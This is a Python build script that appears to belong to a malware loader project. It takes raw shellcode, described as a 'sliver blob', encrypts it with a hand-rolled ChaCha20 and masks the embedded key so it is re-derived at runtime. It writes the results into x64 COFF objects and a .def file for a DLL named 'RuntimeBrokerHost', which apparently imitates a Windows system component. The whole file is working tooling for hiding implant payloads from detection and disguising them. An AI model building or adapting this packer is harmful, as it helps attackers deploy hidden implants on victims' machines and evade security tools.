#!/usr/bin/env python3
"""make_blob_obj.py - emit COFF objects embedding the encrypted shellcode.

The 25 MB sliver blob is 130 MB of hex literals as C source; cl chokes. This
writes minimal COFF objects directly: .rdata bytes plus one external symbol
each.

Crypto: ChaCha20 (RFC 8439). The 32-byte rotation key from --key is hashed
with the nonce into the stream key; the nonce is deterministic (key +
shellcode), so identical inputs produce identical objects. The embedded key
material is nonce || (stream key XOR mask), never the raw stream key - the
runtime re-derives the mask (src/payload/payload_crypto.h).

Usage:
    python tools/make_blob_obj.py --in rbh.bin --key payload.key \
        --out src/payload/generated/shellcode_blob.obj
"""

import argparse
import hashlib
import os
import struct
import sys

# Must match rbh_crypto::kMaskKey in src/payload/payload_crypto.h.
MASK_KEY = bytes.fromhex("0dc753452c0675dad3f3f9ee2ad15cbd6e03c26ff805d15808e5bb9f32b39a3d")

# Known-answer test: ChaCha20(key=00..1f, nonce=00..0b) over 00..c7.
_KAT_KEY = bytes(range(32))
_KAT_NONCE = bytes(range(12))
_KAT_PLAIN = bytes(range(200))
_KAT_CIPHER = bytes.fromhex(
    "103bf312c58e529a312d85bb716dcc9585c0c99bcc87e1a3b7698044c8678054"
    "f5deb846a9f00a57a3c635244e061968343e9166273587c5ab2c30b35e3061d2"
    "c9ba4a436d52e307ffca75b8d450402c9921e0b40521fbeebece759e299df863"
    "8ce14e90827bd7ff5f5b1cb309f9e14c0ef5db07895dceec6ac1a37cec32e0a9"
    "f9f93e4e6191aa6e4c9fc73794f1527e4a4fd5a1fbff66a996ce6a9544e09c20"
    "ed7fce50537c815319f2591c0e3c192f59dee48b3de8f64ff7d48e64c58201f9"
    "61a7017e6df619ab"
)


def _rotl32(value, count):
    return ((value << count) & 0xffffffff) | (value >> (32 - count))


def _quarter_round(x, a, b, c, d):
    x[a] = (x[a] + x[b]) & 0xffffffff
    x[d] ^= x[a]
    x[d] = _rotl32(x[d], 16)
    x[c] = (x[c] + x[d]) & 0xffffffff
    x[b] ^= x[c]
    x[b] = _rotl32(x[b], 12)
    x[a] = (x[a] + x[b]) & 0xffffffff
    x[d] ^= x[a]
    x[d] = _rotl32(x[d], 8)
    x[c] = (x[c] + x[d]) & 0xffffffff
    x[b] ^= x[c]
    x[b] = _rotl32(x[b], 7)


def _chacha_block(key, nonce, counter):
    state = (list(struct.unpack("<4I", b"expand 32-byte k"))
             + list(struct.unpack("<8I", key))
             + [counter]
             + list(struct.unpack("<3I", nonce)))
    x = state[:]
    for _ in range(10):
        _quarter_round(x, 0, 4, 8, 12)
        _quarter_round(x, 1, 5, 9, 13)
        _quarter_round(x, 2, 6, 10, 14)
        _quarter_round(x, 3, 7, 11, 15)
        _quarter_round(x, 0, 5, 10, 15)
        _quarter_round(x, 1, 6, 11, 12)
        _quarter_round(x, 2, 7, 8, 13)
        _quarter_round(x, 3, 4, 9, 14)
    return struct.pack("<16I", *[(x[i] + state[i]) & 0xffffffff for i in range(16)])


def chacha20_xor(key, nonce, data):
    out = bytearray()
    for offset in range(0, len(data), 64):
        keystream = _chacha_block(key, nonce, offset // 64)
        chunk = data[offset:offset + 64]
        out.extend(bytes(a ^ b for a, b in zip(chunk, keystream)))
    return bytes(out)


def selftest():
    if chacha20_xor(_KAT_KEY, _KAT_NONCE, _KAT_PLAIN) != _KAT_CIPHER:
        sys.exit("[!] ChaCha20 known-answer test failed")


def parse_args():
    ap = argparse.ArgumentParser()
    ap.add_argument("--in", dest="infile", required=True, help="raw shellcode .bin")
    ap.add_argument("--key", required=True, help="hex text key file (32 bytes)")
    ap.add_argument("--out", required=True, help="output .obj path")
    ap.add_argument("--symbol", default="g_shellcodeBlob")
    return ap.parse_args()


def write_coff(objpath, symbol, data, section=".rdata"):
    # Minimal COFF x64 object: 1 section (.rdata, initialized data, read),
    # 2 symbols (section def + external data symbol), no relocations.
    strtab_body = b""
    if len(symbol) > 8:
        strtab_body += symbol.encode() + b"\x00"

    sec_name = section.encode()[1:].ljust(8, b"\x00") if section.startswith(".") else section.encode().ljust(8, b"\x00")

    sec_size = len(data)
    file_hdr_size = 20
    sec_hdr_size = 40
    raw_ptr = file_hdr_size + sec_hdr_size
    sym_table_ptr = raw_ptr + sec_size

    sym_table = bytearray()
    # section symbol: name(8) value(4) section(2) type(2) storage(1) aux(1)
    sym_table += sec_name
    sym_table += struct.pack("<I", 0)          # value
    sym_table += struct.pack("<H", 1)          # section number
    sym_table += struct.pack("<H", 0)          # type
    sym_table += b"\x03"                       # storage class: static
    sym_table += b"\x00"                       # no aux
    # external symbol: long name -> offset into string table
    if len(symbol) <= 8:
        sym_table += symbol.encode().ljust(8, b"\x00")
    else:
        # COFF long-name form: first 4 bytes are ZERO, next 4 = string-table
        # offset. Zero offset means the name is in the string table.
        sym_table += struct.pack("<II", 0, 4)
    sym_table += struct.pack("<I", 0)          # value = section offset 0
    sym_table += struct.pack("<H", 1)          # section number
    sym_table += struct.pack("<H", 0)          # type
    sym_table += b"\x02"                       # storage class: external
    sym_table += b"\x00"                       # no aux
    nsyms = 2

    strtab = struct.pack("<I", 4 + len(strtab_body)) + strtab_body

    # COFF x64 header: Machine(2) NumberOfSections(2) TimeDateStamp(4)
    # PointerToSymbolTable(4) NumberOfSymbols(4) SizeOfOptionalHeader(2)
    # Characteristics(2)
    header = struct.pack("<HHIIIHH", 0x8664, 1, 0, sym_table_ptr, nsyms, 0, 0)

    with open(objpath, "wb") as f:
        f.write(header)          # 20 bytes
        f.write(sec_name)        # 8
        f.write(struct.pack("<IIIIIIHHI",
                            sec_size,   # virtual size
                            0,          # virtual address
                            sec_size,   # raw size
                            raw_ptr,    # raw data ptr
                            0,          # reloc ptr
                            0,          # linenums
                            0,          # num relocs
                            0,          # num linenums
                            0x40300040))  # flags: initialized data, read, 16-byte align
        f.write(data)
        f.write(sym_table)
        f.write(strtab)


def main():
    selftest()
    args = parse_args()
    with open(args.infile, "rb") as f:
        shellcode = f.read()
    if not shellcode:
        sys.exit("[!] empty input")
    if shellcode[:2] == b"MZ":
        sys.exit("[!] input looks like a PE, expected raw shellcode")

    with open(args.key, "r") as f:
        seed = bytes.fromhex(f.read().strip())
    if len(seed) != 32:
        sys.exit("[!] key must be 32 bytes of hex")

    # Deterministic per build: fresh seed from rotation => fresh nonce, and
    # identical inputs produce identical objects across mirrors.
    nonce = hashlib.sha256(b"rbh-nonce-v2" + seed + shellcode).digest()[:12]
    master = hashlib.sha256(seed + nonce + b"rbh-payload-v2").digest()
    mask = chacha20_xor(MASK_KEY, nonce, bytes(32))
    key_material = nonce + bytes(a ^ b for a, b in zip(master, mask))
    blob = chacha20_xor(master, nonce, shellcode)

    os.makedirs(os.path.dirname(args.out) or ".", exist_ok=True)
    write_coff(args.out, args.symbol, blob)

    key_out = os.path.join(os.path.dirname(args.out), "shellcode_key.obj")
    write_coff(key_out, "g_shellcodeKeyMaterial", key_material)
    size_out = os.path.join(os.path.dirname(args.out), "shellcode_size.obj")
    write_coff(size_out, "g_shellcodeSize", struct.pack("<Q", len(shellcode)))

    # ---- payload.def ----
    def_path = os.path.join(os.path.dirname(args.out), "payload.def")
    with open(def_path, "w", newline="\n") as f:
        f.write("LIBRARY RuntimeBrokerHost\nEXPORTS\n    HostStart\n")

    print(f"[+] blob obj: {args.out} ({len(blob)} bytes payload, {os.path.getsize(args.out)} file)")
    print(f"[+] key obj:  {key_out}")
    print(f"[+] size obj: {size_out}")
    print(f"[+] def:      {def_path}")


if __name__ == "__main__":
    main()
